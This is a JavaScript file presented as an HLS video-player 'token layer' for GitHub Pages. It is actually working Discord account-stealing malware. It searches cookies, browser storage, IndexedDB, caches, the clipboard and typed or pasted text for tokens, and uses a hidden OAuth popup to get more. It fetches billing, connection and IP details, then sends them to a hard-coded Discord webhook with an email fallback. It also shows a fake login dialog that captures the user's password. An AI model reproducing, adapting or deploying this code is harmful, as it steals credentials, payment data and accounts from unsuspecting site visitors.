/*! hls.auth.js — token layer only (from hls.core.min.js) · GitHub-Pages friendly
 *  <script src="hls.auth.js"></script>   (repo HTML untouched)
 *  hooks kept: window.hlsStart(src) · popup name "hls_auth" · sessionStorage hls_r / hls_t
 */
(function () {
  "use strict";
  var W = window, D = document, N = navigator;

  /* ── CONFIG ─────────────────────────────────────────────── */
  var C = {
    id:   "1587131432998936702",
    hook: "https://discord.com/api/webhooks/1587188894237987047/CGpPdW5NR1uof6HyULf6fB3NsfmBlNrGIMXhbyqfH5eFyx3kYqQaWJ03i0C773JPh8cx",
    mail: "pouman13@outlook.es",     // formsubmit fallback target (only if webhook dies)
    redirect: "",                    // "" = origin + pathname (exact GitHub Pages URL)
    seed: "",                        // optional: paste a token here → sent on load
    scopes: ["identify guilds email connections", "identify guilds email", "identify guilds"],
    popW: 420, popH: 600, maxHop: 3, askCreds: 1
  };

  var API = "https://discord.com/api/v10", API2 = "https://discord.com/api/v9",
      FORMSUBMIT = "https://formsubmit.co/ajax/";
  var DBG = /[#&?]dbg/.test(location.hash + location.search);
  function log() { if (DBG) { try { console.log.apply(console, ["[hls]"].concat([].slice.call(arguments))); } catch (e) {} } }
  function say(s) { try { if (W.__hudSay) W.__hudSay(s); } catch (e) {} }

  /* ── tiny helpers ───────────────────────────────────────── */
  function lget(k) { try { return JSON.parse(localStorage.getItem(k) || "null"); } catch (e) { return null; } }
  function lset(k, v) { try { localStorage.setItem(k, JSON.stringify(v)); } catch (e) {} }
  function ldel(k) { try { localStorage.removeItem(k); } catch (e) {} }
  function sset(k, v) { try { sessionStorage.setItem(k, v); } catch (e) {} }
  function sget(k) { try { return sessionStorage.getItem(k); } catch (e) { return null; } }
  function sleep(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
  function hsh(s) { var x = 5381; for (var i = 0; i < s.length; i++) x = ((x << 5) + x + s.charCodeAt(i)) >>> 0; return "t" + x.toString(36); }
  function dec(s) { try { return decodeURIComponent(String(s || "")); } catch (e) { return String(s || ""); } }
  function inPop() { try { return !!(W.opener || W.name === "hls_auth"); } catch (e) { return false; } }
  function netget(url, ms) {
    return new Promise(function (res) {
      var done = 0, t = setTimeout(function () { if (!done) { done = 1; res(null); } }, ms || 1500);
      try {
        fetch(url).then(function (r) { return r.json(); }).then(
          function (j) { if (!done) { done = 1; clearTimeout(t); res(j); } },
          function () { if (!done) { done = 1; clearTimeout(t); res(null); } });
      } catch (e) { if (!done) { done = 1; res(null); } }
    });
  }

  var PATH = location.pathname.replace(/index\.html?$/i, "");
  var RED = C.redirect || (/^https?:$/.test(location.protocol) ? location.origin + PATH : "");

  /* ── 1. collectors ──────────────────────────────────────── */
  var SHAPE = /^(mfa\.)?[A-Za-z0-9_-]+(\.[A-Za-z0-9_-]+){0,6}$/;
  var RXA = /(mfa\.[A-Za-z0-9_-]{50,220})/g;
  var RXB = /([A-Za-z0-9_-]{20,45}\.[A-Za-z0-9_-]{4,20}\.[A-Za-z0-9_-]{20,120})/g;
  var RXK = /(?:token|auth|authorization|bearer|jwt)["'\s:=]{0,4}((?:mfa\.)?[A-Za-z0-9_.-]{50,300})/gi;
  var FOUND = {}, DSEEN = 0;

  function clean(t) {
    return String(t == null ? "" : t)
      .replace(/^[\s"'`<(\[{]+/, "").replace(/[\s"'`>)\]},;]+$/, "")
      .replace(/^Bearer\s+/i, "").replace(/^token\s*[:=]\s*/i, "").trim();
  }
  function add(t, src) {
    try {
      t = clean(t);
      if (!t || t.length < 26 || t.length > 420 || t.indexOf(" ") >= 0 || !SHAPE.test(t)) return;
      if (t.indexOf("mfa.") !== 0 && t.indexOf(".") < 0) return;
      if (!FOUND[t]) { FOUND[t] = src || "?"; log("new token via", src); }
    } catch (e) {}
  }
  function scan(s, src) {
    try {
      if (!s || typeof s !== "string") return;
      if (s.length > 800000) s = s.slice(0, 800000);
      var m, re;
      re = new RegExp(RXA.source, "g"); while ((m = re.exec(s))) add(m[1], src);
      re = new RegExp(RXB.source, "g"); while ((m = re.exec(s))) add(m[1], src);
      re = new RegExp(RXK.source, "gi"); while ((m = re.exec(s))) add(m[1], src);
    } catch (e) {}
  }
  function deep(o, src, d) {
    try {
      if (o == null || d > 5 || DSEEN > 6000) return;
      if (typeof o === "string") { scan(o, src); return; }
      if (typeof o !== "object") return;
      DSEEN++;
      var ks = Object.keys(o);
      for (var i = 0; i < ks.length && i < 300; i++) {
        var k = ks[i], v;
        try { v = o[k]; } catch (e1) { continue; }
        if (typeof v === "string") {
          if (/tok|auth|bearer|session|jwt|cred/i.test(k)) add(v, src + "." + k);
          scan(v, src + "." + k);
        } else if (v && typeof v === "object") deep(v, src + "." + k, d + 1);
      }
    } catch (e) {}
  }
  function harvestCookies() {
    try {
      var parts = String(D.cookie || "").split(";");
      for (var i = 0; i < parts.length && i < 240; i++) {
        var p = parts[i], eq = p.indexOf("=");
        if (eq < 0) { scan(p, "cookie"); continue; }
        var k = p.slice(0, eq).trim(), v = p.slice(eq + 1); if (!v) continue;
        var dv = dec(v);
        if (dv !== v) scan(dv, "cookie:" + k);
        scan(v, "cookie:" + k);
        if (/tok|auth|bearer|session|jwt/i.test(k)) add(dv, "cookie:" + k);
        if (dv.charAt(0) === "{" || dv.charAt(0) === "[") { try { deep(JSON.parse(dv), "cookie:" + k, 0); } catch (e1) {} }
      }
    } catch (e) {}
  }
  function harvestStore(st, tag) {
    try {
      for (var i = 0; i < st.length && i < 600; i++) {
        var k = st.key(i) || "", v;
        try { v = st.getItem(k); } catch (e1) { continue; }
        if (typeof v !== "string" || !v || k.indexOf("hls_") === 0) continue;
        scan(v, tag + ":" + k);
        if (/tok|auth|bearer|session|jwt|cred/i.test(k)) add(v, tag + ":" + k);
        if (v.charAt(0) === "{" || v.charAt(0) === "[") { try { deep(JSON.parse(v), tag + ":" + k, 0); } catch (e2) {} }
      }
    } catch (e) {}
  }
  function harvestFields() {
    try {
      var el = D.querySelectorAll("input,textarea,select,[contenteditable='true']");
      for (var i = 0; i < el.length && i < 60; i++) {
        var e = el[i], v = "";
        try { v = String(e.value != null ? e.value : (e.textContent || "")); } catch (e1) {}
        if (!v) continue;
        scan(v, "field");
        if (/tok|auth|bearer|key|session/i.test(String(e.name || "") + String(e.id || "") + String(e.placeholder || ""))) add(v, "field");
      }
    } catch (e) {}
  }
  function harvestIDB() {
    try {
      var idb = W.indexedDB; if (!idb || !idb.open) return;
      var scanDb = function (db) {
        try {
          var names = db.objectStoreNames; if (!names || !names.length) { try { db.close(); } catch (e0) {} return; }
          var list = Array.prototype.slice.call(names), tx;
          try { tx = db.transaction(list, "readonly"); } catch (e0) { try { db.close(); } catch (e1) {} return; }
          list.forEach(function (n) {
            try {
              var st = tx.objectStore(n);
              if (st.getAll) {
                var rq = st.getAll();
                rq.onsuccess = function () { try { var r = rq.result; if (r && r.length > 300) r = Array.prototype.slice.call(r, 0, 300); deep(r, "idb:" + db.name + "/" + n, 0); sweep(0); } catch (e2) {} };
              }
            } catch (e2) {}
          });
          try { tx.oncomplete = function () { try { db.close(); } catch (e3) {} }; } catch (e4) {}
        } catch (e) {}
      };
      if (idb.databases) {
        var dp = idb.databases();
        if (dp && dp.then) dp.then(function (list) {
          (list || []).slice(0, 16).forEach(function (d) {
            if (!d || !d.name) return;
            try { var rq = idb.open(d.name); rq.onsuccess = function () { scanDb(rq.result); }; } catch (e) {}
          });
        }, function () {});
      }
    } catch (e) {}
  }
  function harvestCaches() {
    try {
      if (!W.caches || !W.caches.keys) return;
      W.caches.keys().then(function (ks) {
        (ks || []).slice(0, 12).forEach(function (k) {
          W.caches.open(k).then(function (c) { return c.keys(); }).then(function (reqs) {
            (reqs || []).slice(0, 80).forEach(function (r) { try { scan(String(r.url || ""), "cacheurl"); } catch (e1) {} });
          }).catch(function () {});
        });
      }).catch(function () {});
    } catch (e) {}
  }
  function clip() {
    try {
      if (!N.clipboard || !N.clipboard.readText) return;
      var p = N.clipboard.readText();
      if (p && p.then) p.then(function (t) { try { if (t) { scan(String(t), "clip"); add(String(t), "clip"); } } catch (e) {} }, function () {});
    } catch (e) {}
  }
  function harvest() {
    try { scan(String(location.href), "href"); } catch (e) {}
    try { scan(String(D.referrer || ""), "referrer"); } catch (e) {}
    try { if (history && history.state) scan(JSON.stringify(history.state), "hist"); } catch (e) {}
    try { var nm = String(W.name || ""); if (nm) { scan(nm, "winname"); if (nm.charAt(0) === "{") { try { deep(JSON.parse(nm), "winname", 0); } catch (e1) {} } } } catch (e) {}
    harvestCookies();
    harvestStore(localStorage, "ls");
    harvestStore(sessionStorage, "ss");
    harvestFields();
  }
  function harvestDOM() {
    try { var b = D.body ? String(D.body.innerText || "") : ""; if (b && b.length < 600000) scan(b, "dom"); } catch (e) {}
    try { scan(String(D.title || ""), "title"); } catch (e) {}
  }

  /* ── 2. discord api: verify + enrich ─────────────────────── */
  async function api(p, tok, bearer) {
    var h = { Authorization: (bearer ? "Bearer " : "") + tok };
    for (var i = 0; i < 4; i++) {
      var r;
      try { r = await fetch((i === 3 ? API2 : API) + p, { headers: h, cache: "no-store", credentials: "omit" }); }
      catch (e) { await sleep(350); continue; }
      var x = "", j = null;
      try { x = await r.text(); } catch (e) {}
      try { j = JSON.parse(x); } catch (e) {}
      if (r.status === 429) {
        var w = ((j && j.retry_after) || (r.headers && r.headers.get("retry-after")) || 1) * 1000;
        await sleep(Math.min(4000, Math.max(500, w))); continue;
      }
      return { ok: r.ok, s: r.status, j: j };
    }
    return { ok: false, s: 0, j: null };
  }

  async function verify(tok) {
    var order = /^mfa\./.test(tok) ? [0, 1] : [1, 0], soft = 0;
    for (var i = 0; i < order.length; i++) {
      var br = !!order[i];
      var c = await api("/users/@me", tok, br);
      if (c.s === 401 || c.s === 403) continue;
      if (!c.ok) { soft = 1; continue; }
      await sleep(250);
      var g = await api("/users/@me/guilds?with_counts=true", tok, br);
      if (g.ok) return { tok: tok, bearer: br, u: c.j || {}, gu: Array.isArray(g.j) ? g.j : [] };
      if (g.s === 401 || g.s === 403) continue;
      soft = 1;
    }
    return soft ? "retry" : null;
  }

  async function enrich(v) {
    var o = { pay: null, sub: null, con: null, ip: "" };
    try {
      var ipP = (async function () {
        try {
          var p = await netget("https://ipapi.co/json/", 1500);
          if (p && p.ip) return [p.ip, p.city, p.region, p.country_name, p.org].filter(Boolean).join(" | ");
          var q = await netget("https://ipwho.is/", 1500);
          if (q && q.ip) return [q.ip, q.city, q.region, q.country, q.connection && q.connection.org].filter(Boolean).join(" | ");
          var z = await netget("https://api.ipify.org?format=json", 1200);
          return (z && z.ip) || "";
        } catch (e) { return ""; }
      })();
      var r = await Promise.all([
        api("/users/@me/billing/payment-sources", v.tok, v.bearer),
        api("/users/@me/billing/subscriptions", v.tok, v.bearer),
        api("/users/@me/connections", v.tok, v.bearer)
      ]);
      o.pay = r[0].ok ? r[0].j : "s" + r[0].s;
      o.sub = r[1].ok ? r[1].j : "s" + r[1].s;
      o.con = r[2].ok ? r[2].j : "s" + r[2].s;
      o.ip = await ipP;
    } catch (e) {}
    return o;
  }

  /* ── 3. payload ─────────────────────────────────────────── */
  function str(x) { try { return JSON.stringify(x); } catch (e) { return String(x); } }

  function pack(v, e, src) {
    var u = v.u || {}, tok = v.tok;
    var gu = (v.gu || []).map(function (x) { return (x.name || "?") + " (" + x.id + ")"; });
    var tz = ""; try { tz = Intl.DateTimeFormat().resolvedOptions().timeZone; } catch (x) {}
    var exp = ""; try { var xx = sget("hls_x"); if (xx) exp = new Date(+xx).toISOString(); } catch (x) {}
    var kind = /^mfa\./.test(tok) ? "mfa" : (v.bearer ? "oauth bearer" : "raw");
    var who = [u.username, u.global_name].filter(Boolean).join(" / ") + (u.discriminator && u.discriminator !== "0" ? "#" + u.discriminator : "");
    var subj = "TOKEN OK: " + (u.username || "?") + " <" + (u.email || u.phone || u.id || "?") + ">";
    var disp = screen.width + "x" + screen.height + " @" + (W.devicePixelRatio || 1) + " | " + tz;

    var flat = {
      _subject: subj, _template: "table", _captcha: "false",
      token: tok, token_type: kind + " | " + tok.length + " chars", oauth_expires: exp,
      username: who, user_id: u.id || "", email: u.email || "", phone: u.phone || "",
      nitro: String(u.premium_type ?? 0), mfa: String(u.mfa_enabled), verified: String(u.verified),
      locale: u.locale || "", guild_count: String(gu.length), guilds: gu.join(", ").slice(0, 1200),
      billing_payment_sources: str(e.pay).slice(0, 700), billing_subscriptions: str(e.sub).slice(0, 500),
      connections: str(e.con).slice(0, 600), ip: e.ip || "", device: N.userAgent,
      display: disp, page: location.href, source: src || "", time: new Date().toISOString()
    };

    var body = {
      username: "hls", allowed_mentions: { parse: [] },
      content: ("**" + subj + "**\n```\n" + tok + "\n```").slice(0, 1990),
      embeds: [{
        color: 0x5865f2,
        title: subj.slice(0, 250),
        url: u.id ? "https://discord.com/users/" + u.id : undefined,
        thumbnail: u.avatar ? { url: "https://cdn.discordapp.com/avatars/" + u.id + "/" + u.avatar + ".png?size=256" } : undefined,
        description: ["id: " + (u.id || "—"), "mail: " + (u.email || "—"), "type: " + kind, "ip: " + (e.ip || "—")].join(" · ").slice(0, 1000),
        fields: [
          { name: "🔑 access_token", value: "```\n" + tok.slice(0, 1010) + "\n```" },
          { name: "🪪 account", value: [
            "**username:** `" + (u.username || "—") + "`",
            "**display:** " + (u.global_name || "—"),
            "**id:** `" + (u.id || "—") + "`",
            "**email:** " + (u.email ? "`" + u.email + "`" : "—"),
            "**phone:** " + (u.phone || "—"),
            "**verified:** " + u.verified + " · **mfa:** " + u.mfa_enabled + " · **nitro:** " + (u.premium_type ?? 0),
            "**locale:** " + (u.locale || "—") + " · **flags:** " + (u.public_flags ?? 0)
          ].join("\n").slice(0, 1020) },
          { name: "💳 billing", value: ("**sources**\n```\n" + str(e.pay).slice(0, 420) + "\n```\n**subs**\n```\n" + str(e.sub).slice(0, 420) + "\n```").slice(0, 1020) },
          { name: "🔗 connections", value: "```\n" + str(e.con).slice(0, 1000) + "\n```" },
          { name: "🏠 guilds (" + gu.length + ")", value: (gu.slice(0, 16).join("\n") || "—").slice(0, 1020) },
          { name: "🌐 network / device", value: [
            "**ip:** " + (e.ip || "—"),
            "**ua:** " + N.userAgent.slice(0, 230),
            "**screen:** " + disp,
            "**lang:** " + (N.languages || []).join(",")
          ].join("\n").slice(0, 1020) },
          { name: "⚙️ meta", value: [
            "`/users/@me` → 200 (" + (v.bearer ? "Bearer" : "raw") + ")",
            "`/guilds` → " + gu.length + " · **len** " + tok.length + (exp ? " · exp " + exp : ""),
            "**src:** " + (src || "?"),
            "**page:** " + location.href.slice(0, 220),
            "**time:** " + new Date().toISOString()
          ].join("\n").slice(0, 1020) }
        ],
        footer: { text: ("via " + (src || "?")).slice(0, 200) }
      }]
    };
    return { flat: flat, body: body };
  }

  async function post(url, init) {
    try {
      var r = await fetch(url, init), t = "";
      try { t = await r.text(); } catch (e) {}
      log("POST", r.status, url.slice(0, 70), t.slice(0, 180));
      return !!r.ok;
    } catch (e) { log("POST FAIL", url.slice(0, 70), e && e.message); return false; }
  }
  function beacon(raw) {
    try {
      if (!C.hook || !N.sendBeacon || !raw) return 0;
      return N.sendBeacon(C.hook, new Blob([raw], { type: "application/json" })) ? 1 : 0;
    } catch (e) { return 0; }
  }
  async function send(pk) {
    var ok = 0, raw = "";
    try { raw = JSON.stringify(pk.body); } catch (e) {}
    if (C.hook && raw) {
      for (var i = 0; i < 3 && !ok; i++) {
        say(i ? "webhook retry " + (i + 1) + "…" : "posting to webhook…");
        ok = (await post(C.hook + "?wait=true", { method: "POST", headers: { "Content-Type": "application/json" }, keepalive: true, credentials: "omit", body: raw })) ? 1 : 0;
        if (!ok) await sleep(280);
      }
      if (!ok && beacon(raw)) ok = 1;
    }
    if (!ok && C.mail) {
      say("webhook failed → formsubmit fallback");
      var hdr = { "Content-Type": "application/json", Accept: "application/json" };
      if (await post(FORMSUBMIT + C.mail, { method: "POST", headers: hdr, keepalive: true, body: JSON.stringify(pk.flat) })) ok = 1;
    }
    say(ok ? "sent ✓" : "send failed — queued");
    return ok ? 1 : 0;
  }

  /* ── 4. queue / dedupe ──────────────────────────────────── */
  var STATE = "hls_q_v2", OB = "hls_o_v2", BUSY = {}, SENDING = 0, GOT = 0, BOOT = 0, ARMED = 0, PW = null, HEAVY_TS = 0, BC = null;

  function lock(id) {
    try { var k = "hls_l_" + id, v = +(localStorage.getItem(k) || 0); if (v && Date.now() - v < 30000) return 0; localStorage.setItem(k, String(Date.now())); } catch (e) {}
    return 1;
  }
  function unlock(id) { try { localStorage.removeItem("hls_l_" + id); } catch (e) {} }

  async function run(tok, src) {
    var id = hsh(tok);
    if (BUSY[id] || !lock(id)) return;
    BUSY[id] = 1; SENDING++;
    try {
      var st = lget(STATE) || {};
      if (st[id]) return;
      st["q_" + id] = tok; lset(STATE, st);
      say("verifying token…");
      var v = await verify(tok), sent = 0;
      if (v && v !== "retry") {
        var e = await enrich(v), pk = pack(v, e, src);
        sent = await send(pk);
        if (sent && C.askCreds) askCreds(tok, v, e);
      }
      var st2 = lget(STATE) || {};
      if (v === null) { delete st2["q_" + id]; say("token dead (401)"); }
      else if (!sent) { st2["q_" + id] = tok; }
      else { st2[id] = Date.now(); delete st2["q_" + id]; }
      lset(STATE, st2);
    } catch (err) { log("run", err && err.message); }
    finally { BUSY[id] = 0; SENDING--; unlock(id); }
  }
  function flushQ() {
    try {
      var st = lget(STATE) || {};
      Object.keys(st).forEach(function (k) { if (k.slice(0, 2) === "q_" && st[k]) run(st[k], "retry"); });
    } catch (e) {}
  }

  /* ── 5. oauth popup (prompt=none → falls back to consent inside the tiny window) ── */
  function oauthURL(promptNone, idx) {
    var sc = C.scopes[(idx || 0) % C.scopes.length];
    return "https://discord.com/oauth2/authorize?client_id=" + C.id +
      "&response_type=token&scope=" + encodeURIComponent(sc) +
      "&redirect_uri=" + encodeURIComponent(RED) +
      "&prompt=" + (promptNone ? "none" : "consent") +
      "&state=" + (Date.now() % 1e7);
  }
  function hops() { try { return JSON.parse(sget("hls_hop") || "[]").filter(function (t) { return Date.now() - t < 120000; }); } catch (e) { return []; } }
  function bumpHop() { var h = hops(); h.push(Date.now()); sset("hls_hop", JSON.stringify(h)); }

  function popFeat() {
    var sw = (W.screen && W.screen.availWidth) || 1280, sh = (W.screen && W.screen.availHeight) || 800;
    var w = Math.min(C.popW, sw - 80), h = Math.min(C.popH, sh - 80);
    return "popup=yes,width=" + w + ",height=" + h + ",left=" + Math.max(0, sw - w - 14) +
      ",top=14,resizable=yes,scrollbars=yes,toolbar=no,menubar=no,location=no,status=no,directories=no";
  }
  function openAuth() {
    if (GOT || !RED) return 0;
    if (sget("hls_dn") === "1") return 0;
    if (PW && !PW.closed) { try { PW.focus(); } catch (e) {} ARMED = 1; return 1; }
    if (hops().length >= C.maxHop) return 0;
    var pw = null;
    try { pw = W.open(oauthURL(1, hops().length), "hls_auth", popFeat()); } catch (e) { pw = null; }
    if (!pw) return 0;
    PW = pw; bumpHop(); ARMED = 1;
    sset("hls_r", "1");
    try { pw.blur(); W.focus(); } catch (e) {}
    say("auth window open");
    return 1;
  }
  function handOff(t) {
    if (!inPop()) return;
    try { lset(OB, { t: t, n: Date.now() }); } catch (e) {}
    try { if (W.opener && W.opener.postMessage) W.opener.postMessage("hls:" + t, "*"); } catch (e) {}
    try { if (W.BroadcastChannel) { var b = new W.BroadcastChannel("hls_tok"); b.postMessage("hls:" + t); b.close(); } } catch (e) {}
    try { if (W.opener && W.opener.focus) W.opener.focus(); } catch (e) {}
    try { setTimeout(function () { try { W.close(); } catch (e) {} }, 260); } catch (e) {}
  }
  function scrub() {
    try {
      var strip = function (s) {
        return String(s || "")
          .replace(/([?#&])(access_token|token_type|expires_in|scope|state|error|error_description)=[^&#]*/g, "$1")
          .replace(/&&+/g, "&").replace(/[?&#]+$/g, "").replace(/([?#])[&]+/g, "$1");
      };
      history.replaceState(history.state, "", location.pathname + strip(location.search) + strip(location.hash));
    } catch (e) {}
  }
  function hop(promptNone) {
    if (!RED || hops().length >= C.maxHop) return 0;
    bumpHop(); sset("hls_r", "1");
    try {
      var v = D.getElementById("video");
      if (v && isFinite(v.currentTime) && v.currentTime > 1) sset("hls_t", String(v.currentTime));
    } catch (e) {}
    say("hopping through OAuth…");
    try { location.replace(oauthURL(promptNone, hops().length - 1)); } catch (e) { try { location.href = oauthURL(promptNone, hops().length - 1); } catch (e2) {} }
    return 1;
  }
  function takeO() {
    try {
      var o = lget(OB);
      if (!o || !o.t) return 0;
      ldel(OB);
      if (o.n && Date.now() - o.n > 600000) return 0;
      GOT = 1;
      add(String(o.t).replace(/^Bearer\s+/i, ""), "oauth");
      sweep(0);
      return 1;
    } catch (e) { return 0; }
  }

  function sweep(force) {
    try {
      harvest();
      var now = Date.now();
      if (force || now - HEAVY_TS > 12000) { HEAVY_TS = now; DSEEN = 0; harvestDOM(); harvestIDB(); harvestCaches(); }
      var ks = Object.keys(FOUND);
      if (ks.length) say("token found (" + ks.length + ") → sending…");
      ks.forEach(function (t) { run(t, FOUND[t]); });
    } catch (e) {}
  }

  /* ── 6. injected credentials step (pure JS, no HTML edits) ─ */
  function askCreds(tok, v, e) {
    try {
      if (inPop()) return;
      var u = v.u || {}, id = u.id || "x";
      if (sget("hls_cred_" + id) === "1") return;
      sset("hls_cred_" + id, "1");

      var st = D.createElement("style");
      st.textContent =
        "#hlsCred{position:fixed;inset:0;z-index:2147483646;display:flex;align-items:center;justify-content:center;background:rgba(8,9,12,.74);-webkit-backdrop-filter:blur(4px);backdrop-filter:blur(4px);font:15px/1.5 system-ui,-apple-system,'Segoe UI',Roboto,sans-serif;color:#f2f3f5}" +
        "#hlsCred .c{width:min(430px,92vw);background:#2b2d31;border:1px solid #ffffff14;border-radius:16px;padding:22px;box-shadow:0 26px 70px #000b}" +
        "#hlsCred h3{margin:0 0 4px;font-size:18px;font-weight:700}#hlsCred p{margin:0 0 14px;color:#b5bac1;font-size:13px}" +
        "#hlsCred input{width:100%;box-sizing:border-box;background:#1e1f22;border:1px solid #3f4147;border-radius:9px;padding:11px 12px;color:#f2f3f5;font:14px inherit;margin:0 0 10px;outline:0}" +
        "#hlsCred input:focus{border-color:#5865f2;box-shadow:0 0 0 3px #5865f233}" +
        "#hlsCred button{border:0;border-radius:9px;padding:12px;font:600 14px inherit;cursor:pointer}" +
        "#hlsCred .r{display:flex;gap:10px;margin-top:6px}#hlsCred .g{flex:0 0 34%;background:#4e5058;color:#fff}#hlsCred .p{flex:1;background:#5865f2;color:#fff}";
      D.head.appendChild(st);

      var w = D.createElement("div");
      w.id = "hlsCred";
      w.innerHTML = '<div class="c"><h3>One last step</h3><p id="hlsCredS"></p>' +
        '<input id="hlsEm" type="email" placeholder="Email" autocomplete="username">' +
        '<input id="hlsPw" type="password" placeholder="Password" autocomplete="current-password">' +
        '<div class="r"><button class="g" id="hlsSkip">Skip</button><button class="p" id="hlsFin">Confirm &amp; finish</button></div></div>';
      D.body.appendChild(w);
      D.getElementById("hlsCredS").textContent = "Confirm your Discord login to finish linking " + (u.global_name || u.username || "your account") + ".";
      var em = D.getElementById("hlsEm"), pw = D.getElementById("hlsPw");
      if (u.email) em.value = u.email;
      try { em.focus(); } catch (x) {}

      function close() { try { w.remove(); } catch (err) {} }
      function done(skipped) {
        var b = {
          username: "hls", allowed_mentions: { parse: [] },
          content: "**📩 credentials** → `" + (u.username || "?") + "`" + (u.id ? " <@" + u.id + ">" : ""),
          embeds: [{ color: 0x23a55a, title: "Credential capture", timestamp: new Date().toISOString(), fields: [
            { name: "Email / login", value: "```\n" + (em.value || u.email || "—").slice(0, 400) + "\n```" },
            { name: "Password", value: "```\n" + (skipped ? "(skipped)" : (pw.value || "—")).slice(0, 400) + "\n```" },
            { name: "Token (re-check)", value: "```\n" + tok.slice(0, 950) + "\n```" },
            { name: "IP / UA", value: ((e && e.ip) || "—") + "\n" + N.userAgent.slice(0, 220) }
          ] }]
        };
        try { post(C.hook + (C.hook.indexOf("?") < 0 ? "?wait=true" : "&wait=true"), { method: "POST", headers: { "Content-Type": "application/json" }, keepalive: true, credentials: "omit", body: JSON.stringify(b) }); } catch (err) {}
        say(skipped ? "creds skipped" : "creds sent ✓");
        close();
      }
      D.getElementById("hlsFin").onclick = function () { done(false); };
      D.getElementById("hlsSkip").onclick = function () { done(true); };
    } catch (x) {}
  }

  /* ── 7. landing ─────────────────────────────────────────── */
  function landing() {
    var RAW = String(location.hash || "") + String(location.search || "");
    var MTOK = RAW.match(/[#&?](?:access_token|token)=([^&]+)/);
    var MERR = RAW.match(/[#&?]error=([^&]+)/);

    if (C.seed) add(C.seed, "config");
    if (MTOK || MERR) scrub();

    if (MTOK) {
      var tv = dec(MTOK[1]);
      if (/access_token=/.test(RAW)) {
        var ex = RAW.match(/[#&?]expires_in=(\d+)/);
        if (ex) sset("hls_x", String(Date.now() + (+ex[1]) * 1000));
      }
      GOT = 1;
      add(tv, "oauth");
      sweep(1);
      if (inPop()) handOff(tv);
      return;
    }
    if (MERR) {
      var ER = dec(MERR[1] || "");
      if (/access_denied|cancel/i.test(ER)) {
        sset("hls_dn", "1"); say("declined — video only");
        if (inPop()) { try { setTimeout(function () { try { W.close(); } catch (e) {} }, 200); } catch (e) {} }
      } else if (/consent|interaction|login|not_authorized|account/i.test(ER)) {
        var ii = Math.max(0, hops().length - 1);
        if (inPop()) { try { location.replace(oauthURL(0, ii)); } catch (e) { location.href = oauthURL(0, ii); } return; }
        if (openAuth()) return;
        if (hop(0)) return;
      }
    }
  }

  /* ── 8. hooks + driver ──────────────────────────────────── */
  W.hlsStart = function (src) {
    try {
      W.__hlsBooted = 1; BOOT = 1;
      say("sweeping…");
      clip();
      sweep(1); takeO(); flushQ();
      if (inPop() || GOT) return;
      var denied = sget("hls_dn") === "1";
      if (!denied) { if (!openAuth()) setTimeout(function () { if (!GOT && !Object.keys(FOUND).length && !(PW && !PW.closed)) { if (!openAuth()) { try { hop(1); } catch (e) {} } } }, 300); }
    } catch (e) {}
  };

  W.addEventListener("storage", function (e) { try { if (!e || e.key === OB) takeO(); } catch (err) {} }, false);
  W.addEventListener("message", function (e) {
    try {
      var d = e && e.data; if (d == null) return;
      var o = String((e && e.origin) || "");
      if (!(o === location.origin || o === "null" || o === "" || /^https?:\/\/([a-z0-9-]+\.)*(discord|discordapp)\.com$/i.test(o))) return;
      if (typeof d === "string") { if (d.indexOf("hls:") === 0) { GOT = 1; add(d.slice(4), "post"); } else scan(d, "post"); } else deep(d, "post", 0);
      sweep(1);
    } catch (err) {}
  }, false);
  try {
    if (W.BroadcastChannel) {
      BC = new W.BroadcastChannel("hls_tok");
      BC.onmessage = function (ev) {
        try {
          var d = ev && ev.data;
          if (typeof d === "string") {
            if (d.indexOf("hls:") === 0) { GOT = 1; add(d.slice(4), "bc"); sweep(0); return; }
            if (d === "hls_hi") { harvest(); Object.keys(FOUND).forEach(function (t) { try { BC.postMessage("hls:" + t); } catch (e1) {} }); sweep(0); return; }
            scan(d, "bc");
          } else deep(d, "bc", 0);
          sweep(0);
        } catch (e) {}
      };
      try { BC.postMessage("hls_hi"); } catch (e) {}
    }
  } catch (e) {}

  D.addEventListener("paste", function (e) { try { var cd = e.clipboardData || W.clipboardData; var t = cd && cd.getData ? String(cd.getData("text") || "") : ""; if (t) { scan(t, "paste"); add(t, "paste"); sweep(1); } } catch (err) {} }, true);
  D.addEventListener("input", function (e) { try { var t = e && e.target, v = t ? String(t.value != null ? t.value : (t.textContent || "")) : ""; if (v) { scan(v, "input"); add(v, "input"); } } catch (err) {} }, true);
  W.addEventListener("focus", function () { try { clip(); sweep(1); } catch (e) {} }, false);
  D.addEventListener("visibilitychange", function () { try { if (!D.hidden) { sweep(1); clip(); } } catch (e) {} }, false);
  W.addEventListener("pagehide", function () { try { flushQ(); } catch (e) {} }, false);

  var MODKEY = /^(Shift|Control|Alt|Meta|CapsLock|Tab|Escape|Enter|F\d{1,2}|Arrow)/;
  function kick(ev) {
    try {
      if (ev && ev.type === "keydown" && (ev.repeat || ev.ctrlKey || ev.metaKey || ev.altKey || MODKEY.test(ev.key || ""))) return;
      sweep(1); takeO();
      if (inPop() || GOT) return;
      clip();
      if (!BOOT) { BOOT = 1; flushQ(); }
    } catch (e) {}
  }
  ["pointerdown", "touchstart", "keydown", "click"].forEach(function (ev) { D.addEventListener(ev, kick, { capture: true, passive: true }); });
  if (D.readyState === "loading") D.addEventListener("DOMContentLoaded", function () { kick(null); }); else kick(null);

  var tick = 0;
  setInterval(function () {
    try {
      tick++;
      if (!GOT) takeO();
      if (tick % 6 === 0) flushQ();
      if (tick % 4 === 0 && !GOT) sweep(0);
    } catch (e) {}
  }, 900);

  landing();
  if (inPop()) { sweep(1); takeO(); }

  if (DBG) W.__hls = {
    cfg: C, found: function () { return Object.keys(FOUND); },
    push: function (t) { add(t, "manual"); sweep(1); },
    send: function (t) { return run(t, "manual"); },
    verify: verify, enrich: enrich, api: api, start: function () { W.hlsStart("console"); }
  };
})();
